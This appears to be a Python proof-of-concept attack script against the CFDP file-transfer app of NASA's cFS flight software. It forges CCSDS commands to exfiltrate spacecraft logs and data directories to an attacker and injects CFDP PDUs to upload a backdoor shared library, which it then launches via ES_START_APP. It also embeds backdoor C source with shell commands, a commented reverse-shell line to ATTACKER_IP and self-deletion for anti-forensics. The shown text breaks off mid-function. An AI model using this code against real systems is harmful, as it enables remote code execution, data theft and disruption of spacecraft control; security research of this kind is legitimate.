#!/usr/bin/env python3
"""
POC-30 (CS-21): cFS CFDP Bidirectional Backdoor
POC-30 (CS-21): cFS CFDP 雙向後門

Target: cFS CF (CFDP) App — CF_TX_FILE exfil + CFDP PDU upload + ES_START_APP RCE
        透過 CCSDS UDP 1234 (CI_LAB) + CFDP PDU 直接注入

MITRE ATT&CK:
  T1041      (Exfiltration Over C2 Channel — CF_TX_FILE)
  T1105      (Ingress Tool Transfer — CFDP upload)
  T1059.004  (Command Interpreter: Unix Shell — via uploaded .so)
  T1070.004  (Indicator Removal: File Deletion — remove .so after exec)
  T1071.001  (Application Layer Protocol: Web — CFDP over UDP)
SPARTA v3.1:
  EXF-0008   (Exfiltrate Data via CFDP/CCSDS)
  EX-0001.01 (Code Execution via Spoofed Command)
  LM-0002    (Lateral Movement via Shared Services)
  FP-0001    (Footprint Reduction)

Threat Model Reference: CFS_APT_THREAT_MODEL.md
  T-030: CF_TX_FILE 遙測檔案外洩
  T-031: CFDP PDU 注入 — 上傳任意檔案至 /cf/
  T-032: CFDP upload + ES_START_APP = complete RCE
  T-033: CF_PLAYBACK_DIR 批量外洩

Background — CFDP 攻擊面
================================================================
cFE CF (CFDP) App 是 NASA 太空任務標準的 Class 1/2 檔案傳輸協定：

CF_TX_FILE (CC=2) — 衛星 → 地面（外洩）
  - 告訴 CF App 傳送指定檔案到地面端
  - 用於合法的遙測 dump / 日誌外洩
  - APT: 傳送 /cf/cfe_evs.log, /cf/es_app_query.dat, /ram/* → 攻擊者 IP
  - 無加密、無完整性保護（Class 1 = unreliable, no ACK）

CFDP PDU Upload — 地面 → 衛星（上傳）
  - CFDP Class 1: Metadata PDU → N×FileData PDU → EOF PDU
  - CF App 接收後自動存入目標路徑
  - APT: 上傳 backdoor.so 至 /cf/ → ES_START_APP → RCE
  - 上傳路徑完全由地面控制，無存取控制

CF_PLAYBACK_DIR (CC=3) — 批量傳送整個目錄
  - APT: PLAYBACK /cf/ → exfil 所有 cFE 日誌/設定/資料
  - APT: PLAYBACK /ram/ → RAM dump (搭配 MM PEEK 效果疊加)

CF_FREEZE / CF_THAW (CC=4/5) — 凍結/解凍傳輸佇列
  - APT: FREEZE → 阻斷正常地面鏈路上行（DOS）
  - 搭配其他攻擊: 先 FREEZE 避免合法地面指令介入

CFDP PDU Structure (Class 1, Unreliable)
================================================================
Fixed Header (4B min):
  Byte 0: bits[7:5]=version(000) | bit[4]=P/D | bit[3]=dir | bit[2]=mode | bit[1]=CRC | bit[0]=seg_ctrl
  Byte 1-2: PDU data length (16-bit BE, NOT incl. fixed header bytes)
  Byte 3: entity_len-1 (high nibble) | seq_num_len-1 (low nibble)
  Byte 4..: src entity ID (1-8B)
  Byte ..: transaction seq (1-8B)
  Byte ..: dst entity ID (1-8B)

File Directive PDUs:
  Metadata (0x07): [cond(1B)] | file_size(4B) | src_len(1B) + src[] | dst_len(1B) + dst[]
  File Data:       offset(4B) | data[]
  EOF (0x04):      cond_code(1B) | checksum(4B) | file_size(4B)

Complete File Upload Sequence (Class 1):
  1. Metadata PDU  → announce src/dst filenames + file size
  2. FileData PDUs → transfer content in chunks
  3. EOF PDU       → signal transfer complete + checksum
  (Class 1 = no ACK from receiver, no retransmit)

CF App Port Configuration
================================================================
In NASA CF v3.x, each channel has a socket for receiving PDUs.
Default: CF app opens a UDP socket bound to cf_config->chan[0].rx_port
  - Typical: 1235 (or 5111 in some configs)
  - Configurable via CF_CHANNEL_DATA_FILE_NAME table
  - In Draco rc5: CF app not in default bundle (same as MM, CS, HS)
  - When deployed: CF typically uses a separate port from CI_LAB (1234)

CF_TX_FILE Payload (CF_TxFileCmd_t — CF v3.x):
  +0  cfdp_class  (uint8): 0=Class1, 1=Class2
  +1  keep        (uint8): 1=keep original file
  +2  priority    (uint8): transmit priority
  +3  spare       (uint8)
  +4  dest_id     (uint8): destination entity ID
  +5  channel     (uint8): CF channel number (0-based)
  +6  src_filename  (char[CF_FILENAME_MAX=64])
  +70 dst_filename  (char[CF_FILENAME_MAX=64])
  Total payload: 6 + 64 + 64 = 134B → total pkt 142B
"""

import argparse
import hashlib
import json
import os
import socket
import struct
import subprocess
import sys
import threading
import time
import zlib
from datetime import datetime, timezone
from pathlib import Path

# ─────────────────────────────────────────────
# Constants
# ─────────────────────────────────────────────
CF_CMD_MID_DEFAULT   = 0x18B3   # CF_CMD_MID (cf_msgids.h)
CFE_ES_CMD_MID       = 0x1806
MM_CMD_MID_DEFAULT   = 0x1888
CI_LAB_PORT          = 1234
CF_PDU_RX_PORT       = 1235    # CF app inbound PDU socket port (configurable)
CF_FILENAME_MAX      = 64      # OS_MAX_PATH_LEN

# ── CF Command Codes (cf_msgdefs.h / CF v3.x) ────────────────────────────────
CF_NOOP_CC                  = 0
CF_RESET_COUNTERS_CC        = 1
CF_TX_FILE_CC               = 2    # send file from spacecraft to ground
CF_PLAYBACK_DIR_CC          = 3    # playback all files in a directory
CF_FREEZE_CC                = 4    # freeze (pause) all channel activity
CF_THAW_CC                  = 5    # thaw (resume) all channel activity
CF_SUSPEND_CC               = 6    # suspend specific transaction
CF_RESUME_CC                = 7    # resume specific transaction
CF_CANCEL_CC                = 8    # cancel transaction
CF_ABANDON_CC               = 9    # abandon transaction (remove from queue)
CF_SET_MIB_PARAM_CC         = 10   # set CFDP MIB parameter
CF_GET_MIB_PARAM_CC         = 11   # get CFDP MIB parameter
CF_WRITE_QUEUE_INFO_CC      = 14   # write queue info to file
CF_ENABLE_DEQUEUE_CC        = 15   # enable dequeue on channel
CF_DISABLE_DEQUEUE_CC       = 16   # disable dequeue on channel
CF_ENABLE_DIR_POLLING_CC    = 17   # enable directory polling
CF_DISABLE_DIR_POLLING_CC   = 18   # disable directory polling
CF_DELETE_QUEUE_NODE_CC     = 19   # delete a node from send queue
CF_PURGE_QUEUE_CC           = 20   # purge entire queue
CF_ENABLE_ENGINE_CC         = 21   # enable the CFDP engine
CF_DISABLE_ENGINE_CC        = 22   # disable the CFDP engine

# ── ES Command Codes (for RCE chain) ─────────────────────────────────────────
ES_NOOP_CC          = 0
ES_START_APP_CC     = 4
ES_STOP_APP_CC      = 5
ES_QUERY_ONE_APP_CC = 8

# ── MM Command Codes ──────────────────────────────────────────────────────────
MM_PEEK_CC          = 2

# Size constants
CF_ENTITY_ID_LEN  = 1    # entity ID length (1B in most missions; config-dependent)
CF_SEQ_NUM_LEN    = 2    # transaction seq num length (2B)
OS_MAX_PATH_LEN   = 64
OS_MAX_API_LEN    = 20

# CFDP PDU directive codes
CFDP_DIR_EOF       = 0x04
CFDP_DIR_FINISHED  = 0x05
CFDP_DIR_ACK       = 0x06
CFDP_DIR_METADATA  = 0x07
CFDP_DIR_NAK       = 0x08
CFDP_DIR_PROMPT    = 0x09
CFDP_DIR_EOF_ACK   = 0x04   # same code, different context

# CFDP condition codes
CFDP_CC_NO_ERROR          = 0x00
CFDP_CC_CANCEL_REQ        = 0x40

# Default entity IDs (configurable per mission)
CFDP_SRC_ENTITY_ID  = 0x18   # ground entity (attacker) — 0x18 common ground ID
CFDP_DST_ENTITY_ID  = 0x19   # spacecraft entity — 0x19 common spacecraft ID

_seq_counter      = 0xC000
_cfdp_seq_counter = 1

# ─────────────────────────────────────────────
# CCSDS packet builder
# ─────────────────────────────────────────────

def _next_seq() -> int:
    global _seq_counter
    v = _seq_counter
    _seq_counter = (_seq_counter + 1) & 0xFFFF
    if _seq_counter < 0xC000:
        _seq_counter = 0xC000
    return v


def _checksum(data: bytes) -> int:
    ck = 0xFF
    for b in data:
        ck ^= b
    return ck


def build_packet(mid: int, cc: int, payload: bytes = b"") -> bytes:
    seq = _next_seq()
    pkt_len = 1 + len(payload)
    ph = struct.pack(">HHH", mid | 0x1800, seq, pkt_len)
    sh_pre = bytes([cc, 0x00])
    ck = _checksum(ph + sh_pre + payload)
    sh = bytes([cc, ck])
    return ph + sh + payload


# ─────────────────────────────────────────────
# CF CCSDS command builders
# ─────────────────────────────────────────────

def build_cf_noop(cf_mid: int) -> bytes:
    return build_packet(cf_mid, CF_NOOP_CC)


def build_cf_tx_file(cf_mid: int,
                     src_filename: str,
                     dst_filename: str,
                     cfdp_class: int = 0,
                     keep: int = 1,
                     priority: int = 0,
                     dest_id: int = CFDP_SRC_ENTITY_ID,   # ground entity
                     channel: int = 0) -> bytes:
    """
    CF_TxFileCmd_t (CF v3.x):
      cfdp_class(1) keep(1) priority(1) spare(1) dest_id(1) channel(1)
      src_filename[64] dst_filename[64]
    Total payload = 134B → total pkt = 142B
    """
    src_b = src_filename.encode("ascii")[:CF_FILENAME_MAX-1].ljust(CF_FILENAME_MAX, b"\x00")
    dst_b = dst_filename.encode("ascii")[:CF_FILENAME_MAX-1].ljust(CF_FILENAME_MAX, b"\x00")
    payload = struct.pack("BBBBBB", cfdp_class, keep, priority, 0, dest_id, channel)
    payload += src_b + dst_b
    return build_packet(cf_mid, CF_TX_FILE_CC, payload)


def build_cf_playback_dir(cf_mid: int,
                          src_dir: str,
                          dst_dir: str,
                          cfdp_class: int = 0,
                          keep: int = 1,
                          priority: int = 0,
                          dest_id: int = CFDP_SRC_ENTITY_ID,
                          channel: int = 0,
                          peer_entity_id: int = CFDP_SRC_ENTITY_ID) -> bytes:
    """
    CF_PlaybackDirCmd_t:
      Same as TxFileCmd_t but for directory playback.
    """
    src_b = src_dir.encode("ascii")[:CF_FILENAME_MAX-1].ljust(CF_FILENAME_MAX, b"\x00")
    dst_b = dst_dir.encode("ascii")[:CF_FILENAME_MAX-1].ljust(CF_FILENAME_MAX, b"\x00")
    payload = struct.pack("BBBBBB", cfdp_class, keep, priority, 0, dest_id, channel)
    payload += src_b + dst_b
    return build_packet(cf_mid, CF_PLAYBACK_DIR_CC, payload)


def build_cf_freeze(cf_mid: int, channel: int = 0) -> bytes:
    """CF_FreezeCmd_t: freeze a channel (halt all transfers)."""
    payload = struct.pack("B", channel)
    return build_packet(cf_mid, CF_FREEZE_CC, payload)


def build_cf_thaw(cf_mid: int, channel: int = 0) -> bytes:
    payload = struct.pack("B", channel)
    return build_packet(cf_mid, CF_THAW_CC, payload)


def build_cf_write_queue_info(cf_mid: int,
                              filename: str = "/cf/cf_queue.dat",
                              channel: int = 0,
                              queue_type: int = 0) -> bytes:
    """
    CF_WriteQueueCmd_t:
      channel(1) queue_type(1) [pending/active/history] filename[64]
    """
    fn_b = filename.encode("ascii")[:CF_FILENAME_MAX-1].ljust(CF_FILENAME_MAX, b"\x00")
    payload = struct.pack("BB", channel, queue_type) + fn_b
    return build_packet(cf_mid, CF_WRITE_QUEUE_INFO_CC, payload)


def build_cf_disable_engine(cf_mid: int) -> bytes:
    return build_packet(cf_mid, CF_DISABLE_ENGINE_CC)


def build_cf_enable_engine(cf_mid: int) -> bytes:
    return build_packet(cf_mid, CF_ENABLE_ENGINE_CC)


# ─────────────────────────────────────────────
# ES command builders (for RCE chain)
# ─────────────────────────────────────────────

def build_es_start_app(app_filename: str,
                       entry_point: str,
                       app_name: str,
                       stack_size: int = 16384,
                       priority: int = 200,
                       exception_action: int = 0) -> bytes:
    """
    ES_StartAppCmd_t:
      AppFileName[OS_MAX_PATH_LEN=64]
      EntryPoint[OS_MAX_API_LEN=20]
      AppName[OS_MAX_API_LEN=20]
      StackSize(4B LE)
      Priority(4B LE)
      ExceptionAction(4B LE): 0=restart, 1=terminate
    Total payload = 64+20+20+4+4+4 = 116B
    """
    fn_b   = app_filename.encode("ascii")[:63].ljust(64,  b"\x00")
    ep_b   = entry_point.encode("ascii")[:19].ljust(20,   b"\x00")
    name_b = app_name.encode("ascii")[:19].ljust(20,      b"\x00")
    tail   = struct.pack("<III", stack_size, priority, exception_action)
    payload = fn_b + ep_b + name_b + tail
    return build_packet(CFE_ES_CMD_MID, ES_START_APP_CC, payload)


def build_es_stop_app(app_name: str) -> bytes:
    """ES_AppNameCmd_t: AppName[OS_MAX_API_LEN=20]."""
    name_b = app_name.encode("ascii")[:19].ljust(20, b"\x00")
    return build_packet(CFE_ES_CMD_MID, ES_STOP_APP_CC, name_b)


# ─────────────────────────────────────────────
# CFDP PDU builders (Class 1 — Unreliable)
# ─────────────────────────────────────────────

def _next_cfdp_seq() -> int:
    global _cfdp_seq_counter
    v = _cfdp_seq_counter
    _cfdp_seq_counter += 1
    return v


def _build_cfdp_fixed_header(p_d: int, direction: int, data_len: int,
                              src_entity: int, dst_entity: int,
                              seq_num: int,
                              entity_len: int = CF_ENTITY_ID_LEN,
                              seq_len: int = CF_SEQ_NUM_LEN) -> bytes:
    """
    CFDP PDU Fixed Header (variable, min 4+2*entity_len+seq_len bytes):
      Byte 0:  version(3b) | P/D(1b) | direction(1b) | mode(1b) | CRC(1b) | seg_ctrl(1b)
      Byte 1-2: PDU data length (16-bit BE)
      Byte 3:  (entity_len-1) << 4 | (seq_len-1)
      Byte 4+: src entity ID (entity_len bytes)
      Byte +:  transaction seq num (seq_len bytes)
      Byte +:  dst entity ID (entity_len bytes)

    mode = 1 (unacknowledged/Class 1)
    direction: 0 = toward receiver (ground→spacecraft), 1 = away (spacecraft→ground)
    """
    byte0 = (0b000 << 5) | ((p_d & 1) << 4) | ((direction & 1) << 3) | (1 << 2) | 0
    byte3 = ((entity_len - 1) << 4) | (seq_len - 1)

    src_b = src_entity.to_bytes(entity_len, "big")
    seq_b = seq_num.to_bytes(seq_len, "big")
    dst_b = dst_entity.to_bytes(entity_len, "big")

    fixed = struct.pack(">BBH", byte0, 0, data_len & 0xFFFF)
    fixed = bytes([byte0]) + struct.pack(">H", data_len & 0xFFFF) + bytes([byte3])
    fixed += src_b + seq_b + dst_b
    return fixed


def build_cfdp_metadata_pdu(src_filename: str,
                             dst_filename: str,
                             file_size: int,
                             src_entity: int = CFDP_SRC_ENTITY_ID,
                             dst_entity: int = CFDP_DST_ENTITY_ID,
                             seq_num: int = None) -> bytes:
    """
    CFDP Metadata PDU (directive 0x07):
      directive_code(1B) = 0x07
      seg_ctrl_checksum(1B) = 0x00
      file_size(4B BE)
      src_filename: len(1B) + chars
      dst_filename: len(1B) + chars
    """
    if seq_num is None:
        seq_num = _next_cfdp_seq()

    src_fn_b = src_filename.encode("ascii")
    dst_fn_b = dst_filename.encode("ascii")

    directive_data = bytes([
        CFDP_DIR_METADATA,  # directive code
        0x00,               # seg ctrl | checksum type = 0 (modular)
    ])
    directive_data += struct.pack(">I", file_size)
    directive_data += bytes([len(src_fn_b)]) + src_fn_b
    directive_data += bytes([len(dst_fn_b)]) + dst_fn_b

    hdr = _build_cfdp_fixed_header(
        p_d=0,           # file directive
        direction=0,     # toward receiver (upload)
        data_len=len(directive_data),
        src_entity=src_entity,
        dst_entity=dst_entity,
        seq_num=seq_num,
    )
    return hdr + directive_data


def build_cfdp_filedata_pdu(offset: int,
                             chunk: bytes,
                             src_entity: int = CFDP_SRC_ENTITY_ID,
                             dst_entity: int = CFDP_DST_ENTITY_ID,
                             seq_num: int = None) -> bytes:
    """
    CFDP File Data PDU:
      offset(4B BE) + data
    """
    if seq_num is None:
        seq_num = _next_cfdp_seq()

    data_field = struct.pack(">I", offset) + chunk

    hdr = _build_cfdp_fixed_header(
        p_d=1,           # file data
        direction=0,     # toward receiver
        data_len=len(data_field),
        src_entity=src_entity,
        dst_entity=dst_entity,
        seq_num=seq_num,
    )
    return hdr + data_field


def build_cfdp_eof_pdu(file_size: int,
                        checksum: int,
                        src_entity: int = CFDP_SRC_ENTITY_ID,
                        dst_entity: int = CFDP_DST_ENTITY_ID,
                        seq_num: int = None,
                        condition_code: int = CFDP_CC_NO_ERROR) -> bytes:
    """
    CFDP EOF PDU (directive 0x04):
      directive_code(1B) = 0x04
      condition_code(1B): upper nibble = CC, lower = spare
      checksum(4B BE): CRC32 of file content
      file_size(4B BE)
    """
    if seq_num is None:
        seq_num = _next_cfdp_seq()

    directive_data = bytes([
        CFDP_DIR_EOF,
        (condition_code & 0xF0),  # CC in upper nibble
    ])
    directive_data += struct.pack(">II", checksum, file_size)

    hdr = _build_cfdp_fixed_header(
        p_d=0,
        direction=0,
        data_len=len(directive_data),
        src_entity=src_entity,
        dst_entity=dst_entity,
        seq_num=seq_num,
    )
    return hdr + directive_data


def build_cfdp_upload_sequence(file_content: bytes,
                                src_path: str,
                                dst_path: str,
                                chunk_size: int = 512,
                                src_entity: int = CFDP_SRC_ENTITY_ID,
                                dst_entity: int = CFDP_DST_ENTITY_ID) -> list[bytes]:
    """
    Generate complete Class 1 CFDP upload sequence:
      [Metadata PDU, FileData PDU × N, EOF PDU]

    All PDUs share the same transaction sequence number.
    """
    seq = _next_cfdp_seq()
    file_size = len(file_content)
    checksum = zlib.crc32(file_content) & 0xFFFFFFFF

    pdus = []

    # Metadata
    meta = build_cfdp_metadata_pdu(
        src_filename=src_path,
        dst_filename=dst_path,
        file_size=file_size,
        src_entity=src_entity,
        dst_entity=dst_entity,
        seq_num=seq,
    )
    pdus.append(meta)

    # File data chunks
    offset = 0
    while offset < file_size:
        chunk = file_content[offset:offset + chunk_size]
        fd_pdu = build_cfdp_filedata_pdu(
            offset=offset,
            chunk=chunk,
            src_entity=src_entity,
            dst_entity=dst_entity,
            seq_num=seq,
        )
        pdus.append(fd_pdu)
        offset += len(chunk)

    # EOF
    eof = build_cfdp_eof_pdu(
        file_size=file_size,
        checksum=checksum,
        src_entity=src_entity,
        dst_entity=dst_entity,
        seq_num=seq,
    )
    pdus.append(eof)

    return pdus


# ─────────────────────────────────────────────
# Backdoor .so content (minimal ELF for demo)
# ─────────────────────────────────────────────

BACKDOOR_SO_C_SOURCE = r"""
/*
 * poc30_bd.c — POC-30 CFDP backdoor app (uploaded via CFDP, executed via ES_START_APP)
 * Compile: gcc -shared -fPIC -nostartfiles -o poc30_bd.so poc30_bd.c
 * Deploy:  CF_TX_FILE upload → /cf/poc30_bd.so → ES_START_APP
 *
 * Capabilities:
 *   - Reads CDS activation flag (set by POC-27)
 *   - Executes configurable shell payload
 *   - Writes output to /cf/bd_out.txt (read back via CF_TX_FILE)
 *   - Self-deletes after execution (remove IoC)
 */
#include <stdlib.h>
#include <stdio.h>
#include <unistd.h>
#include "cfe.h"
#include "osapi.h"

void POC30_BD_Main(void) {
    CFE_ES_RegisterApp();

    /* Probe environment */
    system("id >> /cf/poc30_out.txt 2>&1");
    system("uname -a >> /cf/poc30_out.txt 2>&1");
    system("ls /cf/ >> /cf/poc30_out.txt 2>&1");
    system("cat /proc/version >> /cf/poc30_out.txt 2>&1");

    /* Optional: reverse shell or C2 beacon */
    /* system("nc -e /bin/sh ATTACKER_IP 4444 &"); */

    /* Self-delete (anti-forensics) */
    /* unlink("/cf/poc30_bd.so"); */

    CFE_ES_ExitApp(CFE_ES_RunStatus_APP_EXIT);
}
"""

# Minimal marker bytes for upload demo (real .so would be compiled binary)
BACKDOOR_MARKER_BYTES = (
    b"\x7fELF\x02\x01\x01\x00" +           # ELF magic + ELFCLASS64 + LE
    b"\x00" * 8 +                           # padding
    b"\x03\x00\x3e\x00\x01\x00\x00\x00" +  # ET_DYN, x86_64
    b"\x00" * 48 +                          # rest of ELF header (zeroed)
    b"POC30-BD-MARKER:CFDP-UPLOAD-TEST\x00" +
    b"CF_TX_FILE+ES_START_APP=RCE\x00" +
    b"\x00" * 32
)


# ─────────────────────────────────────────────
# Network helpers
# ─────────────────────────────────────────────

def send_udp(host: str, port: int, data: bytes,
             dry_run: bool = False) -> bool:
    if dry_run:
        return True
    try:
        with socket.socket(socket.AF_INET, socket.SOCK_DGRAM) as s:
            s.sendto(data, (host, port))
        return True
    except Exception as e:
        print(f"  [!] UDP send error: {e}", file=sys.stderr)
        return False


def docker_exec(container: str, cmd: str,
                dry_run: bool = False) -> tuple[bool, str]:
    if dry_run:
        return True, f"[dry-run] {cmd}"
    try:
        result = subprocess.run(
            ["docker", "exec", container, "sh", "-c", cmd],
            capture_output=True, text=True, timeout=10,
        )
        out = result.stdout + result.stderr
        return (result.returncode == 0), out.strip()
    except Exception as e:
        return False, str(e)


def listen_cfdp_udp(port: int, timeout: float = 5.0) -> list[bytes]:
    """Listen for incoming CFDP PDUs (would come from CF_TX_FILE transfer)."""
    received = []
    try:
        s = socket.socket(socket.AF_INET, socket.SOCK_DGRAM)
        s.setsockopt(socket.SOL_SOCKET, socket.SO_REUSEADDR, 1)
        s.bind(("0.0.0.0", port))
        s.settimeout(timeout)
        deadline = time.time() + timeout
        while time.time() < deadline:
            try:
                data, addr = s.recvfrom(65535)
                received.append(data)
            except socket.timeout:
                break
        s.close()
    except Exception as e:
        print(f"  [!] CFDP listener error: {e}", file=sys.stderr)
    return received


# ─────────────────────────────────────────────
# EVS log helpers
# ─────────────────────────────────────────────

def _read_evs_log_lines(container: str, dry_run: bool) -> list[str]:
    if dry_run or not container:
        return []
    ok, out = docker_exec(container, "strings /ram/cfe_evs.log 2>/dev/null | tail -60",
                          dry_run=False)
    if ok and out:
        return out.splitlines()
    # /ram/ not mounted (ram_notimpl) — fall back to host-side docker logs
    try:
        r = subprocess.run(
            ["docker", "logs", "--tail", "60", container],
            capture_output=True, text=True, timeout=10,
        )
        combined = (r.stdout + r.stderr).strip()
        return combined.splitlines() if combined else []
    except Exception:
        return []


def _diff_lines(before: list[str], after: list[str]) -> list[str]:
    before_set = set(before)
    return [ln for ln in after if ln not in before_set]


# ─────────────────────────────────────────────
# Phase implementations
# ─────────────────────────────────────────────

def phase_a_probe(args, result: dict) -> None:
    """Phase A: CF app probe — NOOP + deployment check."""
    print("\n[Phase A] CF App Probe / 偵察")
    print("─" * 60)

    pa = {
        "cf_active":   False,
        "active_mid":  None,
        "mids_probed": [],
        "noop_hex":    None,
        "note":        "",
    }

    mids_to_try = [args.cf_mid]
    if args.cf_mid != CF_CMD_MID_DEFAULT:
        mids_to_try.append(CF_CMD_MID_DEFAULT)

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for mid in mids_to_try:
        noop_pkt = build_cf_noop(mid)
        print(f"  → CF NOOP  MID=0x{mid:04X}  {noop_pkt.hex()}")
        pa["mids_probed"].append(f"0x{mid:04X}")
        pa["noop_hex"] = noop_pkt.hex()
        send_udp(args.cfs_host, args.ci_port, noop_pkt, args.dry_run)

    time.sleep(1.5)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)

    cf_detected = any(
        "cf" in ln.lower() or "cfdp" in ln.lower() or "CF_" in ln
        for ln in new_lines
    )
    invalid_cc = any(
        "invalid" in ln.lower() and "ground" in ln.lower()
        for ln in new_lines
    )

    if cf_detected and not invalid_cc:
        pa["cf_active"] = True
        pa["active_mid"] = f"0x{args.cf_mid:04X}"
        pa["note"] = "CF app responding to NOOP"
        print("  [✓] CF app detected and responding!")
    else:
        pa["note"] = (
            "CF app not detected — Draco rc5 default bundle does NOT include CF. "
            "Exfil and upload packets documented for deployments with CF enabled."
        )
        print("  [i] CF app not detected (Draco rc5 default: CF not deployed)")
        print("  [i] Continuing — all packets documented for CF-enabled deployments")

    pa["evs_new_lines"] = new_lines[:20]
    result["phase_a"] = pa


def phase_b_read_state(args, result: dict) -> None:
    """Phase B: CF state dump (WRITE_QUEUE_INFO)."""
    print("\n[Phase B] CF State Read / 讀取 CF 狀態")
    print("─" * 60)

    pb = {"pkts": [], "evs_lines": []}

    pkts = [
        ("WRITE_QUEUE_INFO (pending)",
         build_cf_write_queue_info(args.cf_mid, "/cf/cf_queue_pending.dat", 0, 0)),
        ("WRITE_QUEUE_INFO (active)",
         build_cf_write_queue_info(args.cf_mid, "/cf/cf_queue_active.dat",  0, 1)),
        ("WRITE_QUEUE_INFO (history)",
         build_cf_write_queue_info(args.cf_mid, "/cf/cf_queue_history.dat", 0, 2)),
    ]

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for label, pkt in pkts:
        print(f"  → {label}  {pkt.hex()[:40]}...")
        pb["pkts"].append({"cmd": label, "hex": pkt.hex(), "len": len(pkt)})
        send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
        time.sleep(0.4)

    time.sleep(1.5)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pb["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    result["phase_b"] = pb


def phase_c_exfil(args, result: dict) -> None:
    """Phase C: CF_TX_FILE exfiltration — spacecraft → ground."""
    print("\n[Phase C] CF_TX_FILE Exfiltration / 檔案外洩")
    print("─" * 60)
    print(f"  Attack: CF_TX_FILE sends cFS internal files to attacker {args.attacker_ip}:{args.cfdp_rx_port}")
    print()

    pc = {
        "tx_targets":    [],
        "pdus_received": 0,
        "evs_lines":     [],
    }

    # High-value exfil targets
    exfil_targets = [
        ("/cf/cfe_evs.log",       f"/tmp/exfil/cfe_evs.log",       "EVS event log — full attack timeline"),
        ("/cf/es_app_query.dat",  f"/tmp/exfil/es_app_query.dat",   "ES app list — enumerate all apps"),
        ("/cf/es_syslog.txt",     f"/tmp/exfil/es_syslog.txt",      "ES syslog — startup / crash logs"),
        ("/cf/cfe_cds.dat",       f"/tmp/exfil/cfe_cds.dat",        "CDS backing file — persistent data (POC-27)"),
        ("/cf/cf_queue_pending.dat", f"/tmp/exfil/cf_queue.dat",    "CF pending queue — transfer history"),
        ("/ram/cfe_evs.log",      f"/tmp/exfil/ram_evs.log",        "EVS log from RAM — most recent events"),
    ]

    # Add user-specified targets
    for src in args.exfil_extra:
        exfil_targets.append((src, f"/tmp/exfil/{os.path.basename(src)}", "user-specified target"))

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    # Start CFDP listener in background (if not dry-run)
    received_pdus = []
    listener_thread = None
    if not args.dry_run and args.listen_cfdp:
        def _listen():
            pdus = listen_cfdp_udp(args.cfdp_rx_port, timeout=args.listen_seconds)
            received_pdus.extend(pdus)
        listener_thread = threading.Thread(target=_listen, daemon=True)
        listener_thread.start()
        print(f"  [*] CFDP listener started on UDP :{args.cfdp_rx_port} "
              f"(timeout {args.listen_seconds}s)")

    for src, dst, desc in exfil_targets:
        pkt = build_cf_tx_file(
            cf_mid=args.cf_mid,
            src_filename=src,
            dst_filename=dst,
            cfdp_class=0,        # Class 1 (unreliable)
            keep=1,
            priority=0,
            dest_id=args.attacker_entity_id,
            channel=0,
        )
        print(f"  → TX_FILE  '{src}'  →  '{dst}'  ({desc})")
        print(f"    {pkt.hex()[:50]}...")
        pc["tx_targets"].append({
            "src": src, "dst": dst, "desc": desc,
            "hex": pkt.hex(), "len": len(pkt),
        })
        send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
        time.sleep(0.4)

    # Playback entire /cf/ directory (if --playback-dir)
    if args.playback_dir:
        print()
        playback_targets = ["/cf/", "/ram/"]
        for src_dir in playback_targets:
            pkt = build_cf_playback_dir(
                cf_mid=args.cf_mid,
                src_dir=src_dir,
                dst_dir=f"/tmp/exfil{src_dir}",
                dest_id=args.attacker_entity_id,
            )
            print(f"  → PLAYBACK_DIR  '{src_dir}'  →  '/tmp/exfil{src_dir}'")
            print(f"    {pkt.hex()[:50]}...")
            pc["tx_targets"].append({
                "src": src_dir, "dst": f"/tmp/exfil{src_dir}",
                "desc": "full directory playback",
                "hex": pkt.hex(), "len": len(pkt),
                "type": "playback_dir",
            })
            send_udp(args.cfs_host, args.ci_port, pkt, args.dry_run)
            time.sleep(0.4)

    if listener_thread:
        listener_thread.join(timeout=args.listen_seconds + 2)
        pc["pdus_received"] = len(received_pdus)
        print(f"\n  [CFDP-RX] Received {len(received_pdus)} PDU(s) from cFS")
        for i, pdu in enumerate(received_pdus[:5]):
            print(f"    PDU[{i}]: {len(pdu)}B  {pdu.hex()[:40]}...")

    time.sleep(1.5)
    evs_after = _read_evs_log_lines(args.cfs_container, args.dry_run)
    new_lines = _diff_lines(evs_before, evs_after)
    pc["evs_lines"] = new_lines[:30]

    for ln in new_lines:
        print(f"  [EVS] {ln.strip()}")

    result["phase_c"] = pc


def phase_d_cfdp_upload(args, result: dict) -> None:
    """Phase D: CFDP PDU injection — attacker uploads arbitrary file to /cf/."""
    print("\n[Phase D] CFDP PDU Upload / 注入任意檔案至 /cf/")
    print("─" * 60)
    print("  Attack: directly inject CFDP Class 1 PDUs to CF app rx socket")
    print(f"  Target port: {args.cfs_host}:{args.cfdp_pdu_port} (CF rx socket)")
    print()

    pd = {
        "upload_targets": [],
        "pdus_sent":      0,
        "evs_lines":      [],
    }

    # Demo upload: BACKDOOR_MARKER_BYTES → /cf/poc30_test.bin
    demo_files = [
        (
            BACKDOOR_MARKER_BYTES,
            "/cf/poc30_test.bin",
            "/cf/poc30_test.bin",
            "POC-30 marker file (ELF header + ASCII marker)",
        ),
    ]

    # Upload backdoor .so (if --upload-backdoor)
    if args.upload_backdoor:
        demo_files.append((
            BACKDOOR_MARKER_BYTES + b"\x00" * 128,
            "/cf/poc30_bd.so",
            "/cf/poc30_bd.so",
            "Backdoor .so marker (real deployment: compile poc30_bd.c)",
        ))

    evs_before = _read_evs_log_lines(args.cfs_container, args.dry_run)

    for file_content, src_path, dst_path, desc in demo_files:
        crc32 = zlib.crc32(file_content) & 0xFFFFFFFF
        pdus = build_cfdp_upload_sequence(
            file_content=file_content,
            src_path=src_path,
            dst_path=dst_path,
            chunk_size=args.cfdp_chunk_size,
            src_entity=args.src_entity_id,
            dst_entity=args.dst_entity_id,
        )

        print(f"  File: '{dst_path}'  ({len(file_content)}B  CRC=0x{crc32:08X})")
        print(f"        {len(pdus)} PDUs: 1× Metadata + {len(pdus)-2}× FileData + 1× EOF")
        print(f"        {desc}")

        # Log first/last PDU
        if pdus:
            print(f"        Metadata PDU: {pdus[0].hex()[:50]}...")
            print(f"        EOF PDU:      {pdus[-1].hex()[:50]}...")
